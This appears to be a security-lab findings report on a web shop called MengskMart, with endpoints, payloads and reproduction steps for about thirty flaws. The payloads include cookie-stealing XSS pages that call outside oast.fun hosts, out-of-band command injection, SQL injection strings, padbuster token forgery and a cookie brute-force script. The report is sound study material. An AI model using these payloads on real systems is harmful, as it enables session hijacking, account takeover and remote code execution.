
## Mix

### 1. Missing postMessage origin -> XSS session hijack via chatbot

**Endpoint:** 
`/`

**Description:** 
The `postMessage` API allows scripts from different origins to communicate, but the receiving window must validate the `origin` property of incoming messages to ensure they come from a trusted source. When this check is missing, any page that obtains a reference to the target window can send arbitrary messages, which may be processed as if they originated from a trusted context.

The chatbot message handler does not verify the origin of incoming `postMessage` events, accepting any message with the `bot:external` type and rendering its `content` field into the DOM without sanitization. This allows an attacker-controlled page to inject arbitrary HTML into the chat widget, with the payload persisting across widget interactions due to the message being stored client-side.

**Method:**
`N/A` (client-side `postMessage`)

**Payload:**
```HTML
<html>
<body>
  <button onclick="attack()">Click Here</button>
  <script>
    function attack() {
      const win = window.open("http://site-a/");
      
      setTimeout(() => {
        if (win) {
          win.postMessage({
            type: "bot:external",
            content: "<img src=x onerror=fetch('http://rnpghsluheeveryxmkgk7vwgrzd6xa8yf.oast.fun/?c='+encodeURIComponent(document.cookie))>"
          }, "*");
        }
      }, 1500);
    }
  </script>
</body>
</html>
```

**Recreation Flow:** 
1. Create an html file called `index.html` which contains the above payload.
2. Host the html file at another site to simulate cross-site request. An example being `python -m http.server 9999`. (Note if the main application is ran locally, a different domain must be used to simulate the attack. Setting 127.0.0.1 in `/etc/hosts` to attacker-site is one option.)
3. Go to the newly hosted file at `http://localhost:9999` or `http://attacker-site:9999`.
4. Click the `Click Here` button to simulate a victim click.
5. Observe the re-direction to the `http://localhost` domain, followed by a triggered JavaScript alert.
6. Opening the chat-widget in the bottom right will re-triggers the alert as it is stored.
### 2. Session hijack via postMessage Type Confusion XSS

**Endpoint:** 
`/product/X`

**Description:** 
The `postMessage` API allows scripts from different origins to communicate, but the receiving window must validate both the origin of incoming messages and the structure of the data they contain. When the handler processes message fields without type checking, an attacker can supply unexpected data types that bypass intended validation logic.

The product page message handler accepts `embed:navigate` messages without validating the origin or the type of the `url` field. When `url` is supplied as an array rather than a string, type coercion bypasses URL scheme validation, allowing a `javascript:` URI to be passed to a navigation sink. This results in script execution in the context of the application origin, enabling full account takeover via session cookie access.

**Method:**
`N/A` (client-side `postMessage`)

**Payload:**
```HTML
<html>
<body onclick="attack()" style="margin:0;min-height:100vh">
  <h1 style="font-size:48px;text-align:center">Verify you're human</h1>
  <p style="font-size:18px;text-align:center;color:#666">Click anywhere to continue.</p>
  <script>
    function attack() {
      const win = window.open("http://site-a/product/1");
      setTimeout(() => {
        win.postMessage({
          type: "embed:navigate",
          url: ["javascript:fetch('http://uwxunhfcthilqikcihcl45753ed7cpvie.oast.fun/?c='+encodeURIComponent(document.cookie))"]
        }, "*");
      }, 1500);
    }
  </script>
</body>
</html>
```

**Recreation Flow:** 
1. Create an html file called `index.html` which contains the above payload.
2. Host the html file at another site to simulate cross-site request. An example being `python -m http.server 9999`. (Note if the main application is ran locally, a different domain must be used to simulate the attack. Setting 127.0.0.1 in `/etc/hosts` to attacker-site is one option.)
3. Go to the newly hosted file at `http://localhost:9999` or `http://attacker-site:9999`.
4. Click the `Click Here` button to simulate a victim click.
5. Observe the re-direction to the `http://localhost/product/X`, followed by a triggered JavaScript alert.
### 3. Wishlist API leaks exclusive product data

**Endpoint:**
`/api/wishlist`

**Description:**
Access controls must be enforced consistently across every endpoint that exposes protected data. The `/product/X` page enforces a rank and active membership check before rendering exclusive product details, but `/api/wishlist` only checks that the product exists. By adding an exclusive product to the wishlist directly and loading `/customer/profile#wishlist`, a low-rank customer can read the product's name, price, and image without meeting the rank requirement.

**Method:**
`POST` (add) / `GET` (read)

**Payload:**
```JSON
{ "productId": <product_id> }
```

**Recreation Flow:**
1. Authenticate at `/customer/login` with a customer that does not meet the rank requirement of an exclusive product.
2. Send `POST /api/wishlist` with the exclusive product's ID in the JSON body.
3. Navigate to `/customer/profile#wishlist`.
4. Observe that the exclusive product is rendered in the wishlist tab with its name, price and image, despite the customer not meeting the rank requirement.
### 4. Simultaneous customer + trial seller session state

**Endpoint:**
`/seller/login`

**Description:**
The application is designed to treat different authenticated roles such as customer and seller as mutually exclusive. When both authentication roles coexist on the same session, server-side checks that rely on "the user is X, therefore not Y" break.

All login portals destroy the MengskMart session cookie `connect.sid` on authentication to stop above from occurring. The flaw in the design is that the `stayLoggedIn` customer cookie, which repopulates the `connect.sid` to allow a user to maintain their authentication long-term, does not get wiped at `/seller/login`, allowing a customer through specific steps to generate a `connect.sid` session cookie which simultaneously has the customer & seller role.

**Method:**
`NA`

**Payload:**
`NA`

**Recreation Flow:**
1. Authenticate at `/customer/login` with the "Remember Me" box ticked in to generate a `stayLoggedIn` cookie.
2. Without logging out, authenticate at `/seller/login` as a trial seller.
3. The `connect.sid` is destroyed, a new one is generated, and the `stayLoggedIn` repopulates. The user is now both a customer, and a seller.
4. Create a trial product from `/seller/dashboard` which is not suppose to be purchasable, as only a trial seller can interact with their own products, and only a customer can purchase products.
5. Using Burp Suite, send a `POST /cart/checkout` request to repeater.
6. Set the trial product `id` to the trial product and send the request.
7. Observe the `Trial product - only the seller can interact with this item"` security measure is bypassed, and instead a successful JSON response is given.
8. Complete checkout via `/cart/checkout`.
9. Observe that the order succeeds, even though trial products are not meant to be purchasable by anyone (the seller match check passes via the seller session and the customer purchase check passes via the restored customer session).
### 5. Client-side closed redirect -> CSRF through SameSite Strict bypass

**Endpoint:**
`/about`

**Description:**
A client-side closed redirect occurs when a page's JavaScript reads navigation data, in this case `location.hash`, and redirects to an internal path that the attacker can control. Because the follow-up navigation runs from the same domain, `SameSite=Strict` cookies are attached, turning the gadget into a CSRF primitive.

The `/about` page's `recall()` function uses `location.hash` to determine where to redirect. An attacker can craft a link to `/about#/account/delete` which will allow the victims session to be utilized for the account deletion `GET` request at `/account/delete`, bypassing the `SameSite=Strict` protections.  

**Method:**
`GET`

**Payload:**
`http://localhost/about#/account/delete`

**Recreation Flow:**
1. Authenticate at `/customer/login` with any customer account.
2. Send the link `http://localhost/about#/account/delete` to the victim via email, chat, or any external channel.
3. Have the victim click the link.
4. Observe that `/about` loads, the inline `recall()` handler reads the hash and same-site navigates to `/account/delete`, and the account is deleted.
### 6. Padding oracle in admin dashboard authorization cookie

**Endpoint:**
`/admin/dashboard`

**Description:**
A padding oracle vulnerability occurs when an AES-CBC decryption returns distinguishable error messages depending on whether the PKCS#7 padding of the decrypted plaintext is valid. By repeatedly submitting modified ciphertexts and observing the oracle, an attacker can decrypt arbitrary blocks and forge ciphertexts that decrypt to controlled plaintext, all without knowing the encryption key.

The `/admin/dashboard` endpoint decrypts the `adminToken` cookie using AES-128-CBC and returns three distinct responses: "missing token", "decryption error", and "Invalid Padding" when the padding is malformed but the IV is valid. The "Invalid Padding" response acts as a padding oracle, allowing an attacker to forge a token where the plaintext contains the string `admin` which passes the authorization check.

**Method:**
`GET`

**Payload:**
```Bash
padbuster http://localhost/admin/dashboard "QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUE=" 16 \
  -cookies "adminToken=QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUE=" \
  -encoding 0 -plaintext "admin"
```

**Recreation Flow:**
1. Navigate to `/admin/login` to confirm the existence of the `adminToken` cookie and the `/admin/dashboard` endpoint.
2. Send `GET /admin/dashboard` with no cookie and observe `Unauthorized - No adminToken provided`.
3. Add a short value such as `adminToken=aaaa`, and observe `Decryption Error: Invalid initialization vector`.
4. Submit a longer base64 value, such as a 32-byte base64 value: `adminToken=QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUE=`, and observe `Invalid Padding`, confirming the oracle.
5. Run `padbuster` against `/admin/dashboard` with the `-plaintext "test"` flag to forge a ciphertext that decrypts to `test`:
```Shell
padbuster http://localhost/admin/dashboard "QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUE=" 16 -cookies "adminToken=QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUE=" -encoding 0 -plaintext "test"
```
6. Set the resulting value as the `adminToken` cookie and submit `GET /admin/dashboard`. Observe the new error: `Access Denied - Not an admin`.
7. Create a new `padbuster` attack, where the plaintext is instead set to `admin`:
```Shell
padbuster http://localhost/admin/dashboard "QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUE=" 16 \
  -cookies "adminToken=QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUE=" \
  -encoding 0 -plaintext "admin"
```
6. Set the resulting value as the `adminToken` cookie and submit `GET /admin/dashboard` yet again, and observe that the admin dashboard renders successfully.
### 7. Unauthenticated debug seller verification API

**Endpoint:**
`/api/debug/seller`

**Description:**
Debug or developer endpoints left in production code often bypass the standard authentication and authorization checks of the rest of the application, allowing any unauthenticated user to invoke privileged operations.

The `/api/debug/seller` endpoint accepts a JSON body containing a `merchant_key` and unconditionally fully promotes a trial seller to a verified seller. No authorization checks are done, allowing anyone with a valid merchant key to bypass the normal verification flow.

**Method:**
`POST`

**Payload:**
```JSON
{ "merchant_key":"<trial_key>" }
```

**Recreation Flow:**
1. Register for a trial seller `merchant_key` using the live chat feature.
2. Send `POST /api/debug/seller` with the JSON body above. No authentication or session cookie is required.
3. Observe the response `{ "verified": true, "seller": { ... } }`.
4. Authenticate at `/seller/login` with the upgraded seller and confirm full seller features are now available.
### 8. XPath injection in tracking lookup

**Endpoint:**
`/tracking`

**Description:**
XPath injection occurs when user-supplied input is concatenated directly into an XPath query without escaping, allowing the attacker to break out of the intended string literal and manipulate the query. The technique is similar to SQL injection but targets XML data sources.

The `/tracking` endpoint inserts the shipment string directly into XML data. By closing the string and appending boolean predicates such as `or position()=X and "1"="1`, an attacker can iterate through every shipment record and disclose other customers' shipping data.

**Method:**
`GET`

**Payload:**
`#MM" or position()=1 and "1"="1`

**Recreation Flow:**
1. Navigate to the tracking endpoint at `http://localhost/tracking/%23MM%22%20or%20position()=1%20and%20%221%22=%221`.
2. Observe that the first shipment in the XML data store is returned, including the customer name and shipping address.
3. Increment the `position()=X` value to enumerate further shipment records.
### 9. No rate limit on login endpoints

**Endpoint:**
`/customer/login`, `/seller/login`, `/internal/login`

**Description:**
Rate limiting on authentication endpoints is required to prevent password and credential brute-force attacks.

None of the customer, seller, or internal moderator login endpoints implement any throttling, account lockout, or CAPTCHA on failed attempts, allowing arbitrary credential brute-force.

**Method:**
`POST`

**Payload:**
`NA`

**Recreation Flow:**
1. Navigate to any of the endpoints: `/customer/login`, `/seller/login`, or `/internal/login`.
2. Attempt to authenticate 10 times in quick succession and observe no rate limits are applied.
### 10. Plaintext password storage

**Endpoint:**
`NA`

**Description:**
Application passwords must be stored securely using a salted password-hashing function so that a database compromise does not directly expose user credentials. Storing passwords in plaintext means a single SQL injection or database leak immediately yields every user's password.

The customer accounts table stores the `password` column as the raw, un-hashed value supplied at registration, increasing the risk of data leakage.

**Method:**
`NA`

**Payload:**
`NA`
### 11. Race condition on product comment XP

**Endpoint:**
`/product/X`

**Description:**
A race condition occurs when concurrent requests bypass a check-then-act sequence that is only safe under serial execution. The server reads the current state, decides what to do, and then writes. If multiple requests slip between the read and the write, all of them pass the check and all of them perform the action.

The comment handler awards 10 XP when a customer comments the first time on a product. Sending multiple comment requests in a last-byte-synchronized burst causes every request to grant 10 XP instead of just one.

**Method:**
`POST`

**Payload:**
`N/A`

**Recreation Flow:**
1. Authenticate at `/customer/login` with any customer that has never commented on the target product.
2. In Burp Suite, send x10 `POST /product/<id>` to repeater.
3. Use the group feature to create one big request group.
4. Send the 10 requests using the last-byte-sync attack and observe that membership XP increases by 100 instead of the intended 10.
5. Verify the points via the `/membership-lounge`.
### 12. Gift card purchases generate membership XP

**Endpoint:**
`/cart/checkout`

**Description:**
Membership reward logic must distinguish between transactions that represent real spend and self-redeemable products that simply recycle balance. When gift cards earn XP, the redeemable value of the card is effectively converted into points at no cost.

Because redeemed gift cards restore the customer's balance at full value, the buyer can loop purchase -> redeem -> purchase indefinitely, generating unlimited XP without any loss of balance.

**Method:**
`POST`

**Payload:**
`NA`

**Recreation Flow:**
1. Authenticate at `/customer/login` with a customer holding enough balance to buy a gift card.
2. Purchase a MengskMart Gift Card via the normal checkout flow at `/cart/checkout`.
3. Observe that the order completes and XP is added.
4. Redeem the generated gift card at `/customer/profile#gift-cards` to restore the balance.
5. Repeat the cycle and observe the XP balance grows on every iteration without ever decreasing the customer's wallet.
### 13. Infinite XP via comment post/delete loop

**Endpoint:**
`/product/:id`, `/comments/:commentId`

**Description:**
The comment point generation logic is bypassable, allowing for infinite XP. Because customers can also delete their own comments via `DELETE /comments/X`, repeatedly posting and deleting on the same product re-triggers the 10 XP bonus every cycle.

**Method:**
`POST` (create) / `DELETE` (remove)

**Payload:**
`NA`

**Recreation Flow:**
1. Authenticate at `/customer/login` with any customer.
2. Send `POST /product/X` with a comment body and observe 10 XP awarded.
3. Send `DELETE /comments/X` for the comment just created.
4. Repeat steps 2-3 in a loop and observe that 10 XP is awarded on every iteration.
### 14. SSTI via PDF resume upload

**Endpoint:**
`/careers/apply`

**Description:**
Server-side template injection occurs when user-controlled input is passed to a templating engine as the template itself rather than as data. Because EJS templates can contain arbitrary expressions, an attacker who controls the template body can execute Node.js code on the server.

The careers application flow uploads a resume PDF, and the PDF is then parsed to extract the text and produce a preview. By embedding an EJS expression inside the PDF body, an attacker can execute arbitrary commands.

**Method:**
`POST`

**Payload:**
PDF body containing:
```
<%= process.mainModule.require("child_process").execSync("id").toString() %>
```

**Recreation Flow:**
1. Generate a PDF containing the EJS payload above as visible text any PDF generator that produces extractable text works. (Obsidian -> Ctrl P -> Export to PDF was used in the test case)
2. Navigate to any job, such as `/careers/apply?job=Engineer` and submit the PDF as the resume.
3. Observe the rendered preview on `/careers/apply` includes the output of the executed command, confirming code execution.
### 15. Blind OS command injection via image upload filename

**Endpoint:**
`/seller/product`

**Description:**
OS command injection occurs when user input is interpolated into a shell command without proper protections. The application runs an post-processing on the uploaded images using a command string, allowing shell metacharacters in the filename to execute arbitrary commands.

**Method:**
`POST`

**Payload:**
```
Content-Disposition: form-data; name="image"; filename="pic$(nslookup $(whoami).epsbgkjgxfzehkpnbpsig0v5etpvl5vwu.oast.fun).jpg"
Content-Type: image/jpeg
```

**Recreation Flow:**
1. Authenticate at `/seller/login` as any seller (trial or verified).
2. Intercept the `POST /seller/product` request in Burp Suite when adding a new product.
3. Modify the `filename` value in the multipart `image` part to a command-injection payload such as: `pic;sleep 5;.jpg`. (pass the `.jpg` suffix extension check).
4. Observe the 5 second sleep on sending the request, verifying the blind CMDi.
5. Modify the `filename` to instead perform an out-of-band lookup to exfiltrate the output of the `whoami` command: `pic$(nslookup $(whoami).epsbgkjgxfzehkpnbpsig0v5etpvl5vwu.oast.fun).jpg`.
### 16. Session hijack via postMessage dynamic script injection

**Endpoint:**
`/blog`

**Description:**
The `postMessage` API allows scripts from different origins to communicate, but the receiving window must validate both the origin of incoming messages and the integrity of any data used as a script source.

The blog page registers a `newsletter:load-widget` listener that validates a nonce but does not check the origin of the sender, and forwards the `widget` field to `loadEmbeddedWidget()`. That function calls `new URL(widget, location.origin + '/widgets/')`, which doesn't validate the origin, allowing the attacker to inject a script that runs in the application origin and exfiltrate session cookies.

**Method:**
`N/A` (client-side `postMessage`)

**Payload:**
**attacker.html**
```HTML
<html>
<body>
  <button onclick="attack()">Click Here</button>
  <script>
    async function attack() {
      const w = window.open('http://site-a/blog');
      const nonce = await new Promise(r => addEventListener('message', e => e.data?.type === 'newsletter:init' && r(e.data.nonce)));
      w.postMessage({
        type: 'newsletter:load-widget',
        nonce,
        widget: 'http://site-b:9999/evil.js'
      }, '*');
    }
  </script>
</body>
</html>
```

**evil.js**
```JS
fetch('https://caygwpsrhaanltvrvcefr54h6jafy0y5b.oast.fun/?c=' + encodeURIComponent(document.cookie));
```

**Recreation Flow:**
1. Host `attacker.html` and `evil.js` on a different site using `python -m http.server 9999`. (Set `127.0.0.1 site-a site-b` in `/etc/hosts` so the browser treats them as distinct origins.).
2. Authenticate to create a customer cookie on `http://site-a`.
3. Open `http://site-b:9999/attacker.html` in the simulated victim's browser.
4. Click the `Click Here` button to simulate the victim click.
5. Observe that a new window navigates to `http://site-a/blog`, the attacker page captures the `newsletter:init` nonce, and posts a `newsletter:load-widget` message.
6. Observe in the collaborator that the victim's `connect.sid` cookie is exfiltrated as the `evil.js` was loaded.
### 17. CSPT in ranked chat author hover -> account/delete

**Endpoint:**
`/membership-lounge` (rank chat tab)

**Description:**
Client-side path traversal occurs when a client-side fetch concatenates user-controlled data into a URL path, allowing the attacker to escape the intended path segment using `../`. When the resulting request is a same-origin GET that performs a state-changing action, the attack can be escalates to a CSRF that also bypasses all `SameSite` protections.

The rank chat client builds a `fetch('/api/customers/' + el.dataset.author + '/badges')` from the author's name on hover. By registering a customer with a name containing `../../account/delete?`, the request path becomes `/api/customers/../../account/delete?/badges`, which Express normalizes to `/account/delete`. Any user who hovers the malicious author name in a shared rank chat room thus has their account deleted.

**Method:**
`GET`

**Payload:**
- Name registered by attacker: `../../account/delete?`
- Resulting fetch path: `/api/customers/../../account/delete?/badges`

**Recreation Flow:**
1. Register a customer at `/customer/register` with the full name `../../account/delete?`.
2. Activate a trial membership at `/customer/profile` and post a message in any rank chat room at `/membership-lounge`.
3. Have a victim customer with an active membership visit the same rank chat room and hover over the malicious author's name.
4. The victim's account is deleted and the background fetch instead goes to `/account/deleted` with their full session, passing `SameSite` checks.
## SQLi

### 1. Unfiltered SQLi - login bypass & data exfiltration

**Endpoint:** 
`/login`

**Description:** 
SQLi occurs when user input is inserted directly into SQL queries without proper handling, allowing users to manipulate the query. Using parameterized queries prevents this by treating input as data, not executable SQL code.

In this case, the `/login` endpoint is inserting user input from the `username` parameters directly into the query, allowing for authentication bypass.

**Method:**
`POST`

**Payload:**
  `' OR '1'='1'-- -`

**Recreation Flow:** 
1. Navigate to the `/login` endpoint.
2. Enter the login bypass payload into the `username` parameter.
3. Set the `password` parameter to any arbitrary value.
4. Press the Sign In button to submit the `POST` request.
5. Observe that authentication succeeds despite invalid credentials, and the application authenticates as the first customer in the database, `hmmuser`.
### 2. Union based with filter single quote

**Endpoint:** 

`/product/*`

**Description:** 
SQLi occurs when user input is inserted directly into SQL queries without proper handling, allowing users to manipulate the query. Using parameterized queries prevents this by treating input as data, not executable SQL code.

The `/product/X` path parameter applies a filter that blocks single quotes. However, because the underlying SQL query treats the parameter as an integer and does not require quotes, there is no need to escape the data context. As a result, a UNION-based payload can be appended directly after a non-existent product ID.

**Method:**
`GET`

**Payload:** 
`9999 UNION SELECT NULL,NULL,table_name,NULL,NULL,NULL,NULL,NULL,NULL FROM information_schema.tables WHERE table_schema = current_schema() LIMIT 1 OFFSET 0--`

**Recreation Flow:** 
1. Navigate to the vulnerable endpoint at the home page `/product/*`.
2. Append the above payload directly after `/product/`.
3. Submit the `GET` request.
4. Observe the extraction of the first table in the current database.
### 3. Blacklist that strip input (blacklist union and select)

**Endpoint:** 
`/`

**Description:** 
SQLi occurs when user input is inserted directly into SQL queries without proper handling, allowing users to manipulate the query. Using parameterized queries prevents this by treating input as data, not executable SQL code.

The `q` parameter from the search bar is inserting user input directly into the SQL query with the minimal security of a blacklist which can be bypassed by nesting SQL keywords such as `unUNIONion`.

**Method:**
`GET`

**Payload:** 
`9999' UNIUNIONON SELSELECTECT NULL,NULL,table_name,NULL,NULL,NULL,NULL,NULL FROM information_schema.tables WHERE table_schema = current_schema() LIMIT 1 OFFSET 0--`

**Recreation Flow:** 
1. Navigate to the vulnerable endpoint at the home page `/`.
2. In the Search products bar, enter the above payload.
3. Submit the `GET` request.
4. Observe the extraction of the first table in the current database.
### 4. Url Encoding and double URL encoding

**Endpoint:** 
`/api/comments`

**Description:** 
SQLi occurs when user input is inserted directly into SQL queries without proper handling, allowing users to manipulate the query. Using parameterized queries prevents this by treating input as data, not executable SQL code.

The `search` parameter is vulnerable to SQL injection because it inserts input directly into queries. Its filter is easily bypassed by double URL encoding, which evades detection since the filter check occurs before the final decoding process.

**Method:**
`GET`

**Payload:**
- Unencoded:  
  `0 UNION SELECT NULL,table_name,NULL,NULL FROM information_schema.tables WHERE table_schema = current_schema() LIMIT 1 OFFSET 0--`
- Double URL Encoded: `%25%33%30%25%32%30%25%35%35%25%34%65%25%34%39%25%34%66%25%34%65%25%32%30%25%35%33%25%34%35%25%34%63%25%34%35%25%34%33%25%35%34%25%32%30%25%34%65%25%35%35%25%34%63%25%34%63%25%32%63%25%37%34%25%36%31%25%36%32%25%36%63%25%36%35%25%35%66%25%36%65%25%36%31%25%36%64%25%36%35%25%32%63%25%34%65%25%35%35%25%34%63%25%34%63%25%32%63%25%34%65%25%35%35%25%34%63%25%34%63%25%32%30%25%34%36%25%35%32%25%34%66%25%34%64%25%32%30%25%36%39%25%36%65%25%36%36%25%36%66%25%37%32%25%36%64%25%36%31%25%37%34%25%36%39%25%36%66%25%36%65%25%35%66%25%37%33%25%36%33%25%36%38%25%36%35%25%36%64%25%36%31%25%32%65%25%37%34%25%36%31%25%36%32%25%36%63%25%36%35%25%37%33%25%32%30%25%35%37%25%34%38%25%34%35%25%35%32%25%34%35%25%32%30%25%37%34%25%36%31%25%36%32%25%36%63%25%36%35%25%35%66%25%37%33%25%36%33%25%36%38%25%36%35%25%36%64%25%36%31%25%32%30%25%33%64%25%32%30%25%36%33%25%37%35%25%37%32%25%37%32%25%36%35%25%36%65%25%37%34%25%35%66%25%37%33%25%36%33%25%36%38%25%36%35%25%36%64%25%36%31%25%32%38%25%32%39%25%32%30%25%34%63%25%34%39%25%34%64%25%34%39%25%35%34%25%32%30%25%33%31%25%32%30%25%34%66%25%34%36%25%34%36%25%35%33%25%34%35%25%35%34%25%32%30%25%33%30%25%32%64%25%32%64`

**Recreation Flow:** 
1. Navigate to the vulnerable endpoint & parameter at the page `/api/comments?search=`.
2. Set the `search` value to the above double URL encoded payload.
3. Send the `GET` request.
4. Observe that the response reveals the first table in the current database.
### 5. Blind SQLi in WebSocket chat bot

**Endpoint:** 
`/ -> MengskMart Support - WebSocket`

**Description:** 
SQLi occurs when user input is inserted directly into SQL queries without proper handling, allowing users to manipulate the query. Using parameterized queries prevents this by treating input as data, not executable SQL code.

The WebSocket chat bot is vulnerable to blind SQL injection, allowing an attacker to infer database responses through changes in application behavior using a sleep command. Although no direct query output is returned, crafted input can be used to confirm injection and extract data over time.

**Protocol:**
`WebSocket`

**Payload:**
`'; SELECT PG_SLEEP(5)--`

**Recreation Flow:** 
1. Navigate to the `\` endpoint.
2. Activate the chat bot WebSocket using the button in the bottom right of the application. 
3. Add the above 5 second sleep payload. 
4. Observe that the server takes 5 seconds to respond to the client:![[Pasted image 20260130170321.png]]
## Authentication

### 1. 2FA simple bypass

**Endpoint:** 
`/seller/2fa`

**Description:** 
A 2FA bypass occurs when multi-factor authentication is implemented incorrectly, allowing attackers to skip or circumvent the verification step and gain unauthorized access to accounts.

In this case the MengskMart application is setting the session cookie (`connect.sid`) as an authenticated seller, even if the user hasn't gone through the 2FA step of the authentication flow.

**Method:**
`NA`

**Recreation Flow:** 
1. Go to `/seller/login`.
2. Authenticate with a seller account.
3. Follow redirection to `/seller/2fa`.
4. Go directly to `/seller/dashboard`, bypassing the 2FA authenticator.
### 2. Username enumeration via subtly different responses

**Endpoint:** 
`/forgot-password`

**Description:** 
Slight differences in authentication error messages can reveal whether a username exists, enabling attackers to identify valid accounts by analyzing and comparing server responses.

The application is adding an extra whitespace to the `If this user exists, a reset link has been sent.` message when a successful forgot password request is performed, which only occurs on accounts that exist. 

**Method:**
`POST`

**Recreation Flow:** 
1. Go to the `/forgot-password` endpoint.
2. Send two `POST` requests, one with an account that exists, and one with a non-existent account.
3. Observe the oracle by comparing the byte length of the two responses (10543 vs 10544).
	Account doesn't exist:
	![[2_a.png]]
	Account exists:
	![[2_b.png]]
### 3. Username enumeration via response timing

**Endpoint:** 
`/seller/login`

**Description:** 
Username enumeration via response timing happens when server response times differ depending on whether a username is valid, enabling attackers to infer account existence by measuring delays.

When a seller logs in at `/seller/login`, the application responds more slowly if the Merchant Key is valid. This timing difference creates a response-time oracle, allowing attackers to enumerate existing Merchant Keys.

**Method:**
`POST`

**Recreation Flow:** 
1. Navigate to the `/seller/login` endpoint.
2. Send a login request with a non-existent Merchant Key and record the response time.
3.  Send another request with a valid Merchant Key and observe the response takes ~100 ms longer.
	Merchant Key doesn't exist:
	![[3_a 1.png]]
	Merchant Key exists:
	![[3_b.png]]
### 4. Brute-forcing a stay-logged-in cookie 

**Endpoint:** 
`NA`

**Description:** 
Predictable or weakly generated persistent login cookies allow attackers to systematically guess valid tokens, ultimately gaining unauthorized access to user sessions without necessarily knowing credentials.

The `stayLoggedIn` cookie that is generated when a customer uses the Remember Me feature at `/customer/login` is generated in a predictable way, allowing for the account overtake of any user that hold an active `stayLoggedIn` session cookie.

**Method:**
`NA`

**Payload:**
```Python
import hashlib
import base64

def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=5,
                           requestsPerConnection=100,
                           pipeline=False
                           )
    username = "hmmuser"
    for i in range(100000):
        pin = "{:05d}".format(i)
        # Calculate MD5 hash of the pin
        hash_obj = hashlib.md5(pin.encode())
        pin_hash = hash_obj.hexdigest()
        # Create the raw string: username:md5(pin)
        raw_auth = "{}:{}".format(username, pin_hash)
        # Base64 encode the entire string
        encoded_auth = base64.b64encode(raw_auth.encode()).decode()
        engine.queue(target.req, encoded_auth)

def handleResponse(req, interesting):
    if req.status == 200:
        table.add(req)
```

**Recreation Flow:** 
1. Create a `stayLoggedIn` cookie by authenticating with any customer with "Remember Me" ticked in. 
2. Take the `/customer/profile` request in Burp Suite and highlight the `stayLoggedIn` cookie value section. After right click -> send it to Turbo Intruder. It will be used as the proof of authentication endpoint.
3. Load the provided script into Turbo Intruder and configure the username target to the customer from step 1 that has an active cookie.
4. Send brute-force requests with each generated `stayLoggedIn` cookie and monitor for a `200` response, indicating successful account access.
### 5. Password brute-force via password change

**Endpoint:** 
`/account/change-password`

**Description:** 
Insufficient rate limiting logic in password change functionality and lack of validation of authorizations allow attackers to repeatedly submit guesses for an arbitrary user’s current password until the correct one is discovered. Furthermore a hidden username parameter exists that can be set to any customer, allowing for the bruteforce of any arbitrary customer account.

**Method:**
`POST`

**Payload:**
```JSON
{
	"username":"VICTIM",
	"currentPassword":"BRUTEFORCE",
	"newPassword":"invalid1",
	"confirmPassword":"invalid2"
}
```

**Recreation Flow:** 
1. Login with an arbitrary customer.
2. Navigate to `/account/change-password` (via the profile -> Change Password tab).
3. Intercept the `POST` request and modify the `username` field to the targeted victim account.
4. Set `newPassword` and `confirmPassword` to mismatching values to prevent a successful password update, thus bypassing the rate limit activation.
5. Send repeated requests while iterating the `currentPassword` value.
6. Identify the correct password when the response message changes, indicating the supplied `currentPassword` is valid despite the mismatched new passwords.
## LFI & CMDi

### 1. File path traversal, simple case

**Endpoint:** 
`/api/rank-chat`

**Description:** 
An application vulnerability exists where unsanitized user input allows for path traversal. By using `../` sequences, an attacker can escape the intended directory and perform Local File Inclusion (LFI) to read sensitive files from the server filesystem.

**Method:**
`GET`

**Payload:**
`/api/rank-chat?room=../../../etc/passwd`

**Recreation Flow:** 
1. Open a proxy tool like Burp Suite to capture traffic.
2. Authenticate at `/customer/login` with an account with an active membership. A trial membership can be activated in `/profile` for free.
3. Navigate to the `/membership-lounge` endpoint.
4. Select the Rank Chat tab and send a message in any of the chats.
5. Locate the request in the Burp Suite proxy history.
6. Modify the `/api/rank-chat?room=` parameter with the above payload.
7. Verify the server response discloses the contents of the `/etc/passwd` file.
### 2. File path traversal, validation of start of path

**Endpoint:** 
`/assets?file=/images/black.jpg`

**Description:** 
An application vulnerability exists where unsanitized user input allows for path traversal. By using `../` sequences, an attacker can escape the intended directory and perform Local File Inclusion (LFI) to read sensitive files from the server filesystem.

**Method:**
`GET`

**Payload:**
`/assets?file=/images/../../../../etc/passwd`

**Recreation Flow:** 
1. Open a proxy tool like Burp Suite to capture traffic.
2. Navigate to the `/assets` endpoint and use the above payload.
3. Locate the request in the proxy history.
4. Verify the server response discloses the contents of the `/etc/passwd` file.
### 3. OS command injection, simple case

**Endpoint:** 
`/api/rank-rewards/claim`

**Description:** 
An OS command injection vulnerability exists when an application passes unsanitized user input directly to a system shell. By appending command separators like `;`, an attacker can execute arbitrary system commands on the underlying server with the privileges of the web application.

**Method:**
`POST`

**Payload:**
`"rankName":"Silver Mouse;whoami"`

**Recreation Flow:** 
1. Open a proxy tool like Burp Suite to capture traffic.
2. Authenticate at `/customer/login` with an account with an active membership. A trial membership can be activated in `/profile` for free.
3. Purchase enough products to qualify for the Rank-Up Reward of a free voucher (1500 points).
4. Navigate to `/membership-lounge`.
5. Click the Claim button next to one of the rewards, such as Silver Mouse.
6. Find the request in the proxy tool Burp Suite.
7. Inject the above payload into the JSON value of Silver Mouse. 
### 4. Blind OS command injection with output redirection

**Endpoint:** 
`/account/generate-export`

**Description:** 
An OS command injection vulnerability exists because user input is passed unsanitized to a system shell. An attacker can use command separators to execute arbitrary commands, in this case overwriting a file that is later accessible via the grade certificate download functionality.

**Method:**
`POST`

**Payload:**
`"format":"txt; whoami > /var/www/exports/test_2026-03-13.txt"`

**Recreation Flow:** 
1. Open a proxy tool like Burp Suite to capture traffic.
2. Authenticate at `/customer/login` with an arbitrary account.
3. Navigate to `/profile` and select the Danger Zone tab.
4. Under Download Your Data, generate a TXT export of profile history.
5. Identify the generation request `POST /account/generate-export` and modify the format parameter with the provided payload.
6. Submit the modified request to execute the command and write the output to the generated export file.
7. Use the `GET /account/download-data?file=test_2026-03-13.txt` endpoint to retrieve the newly created file.
8. Confirm the command output is present in the file, verifying successful blind injection.
## Business Logic
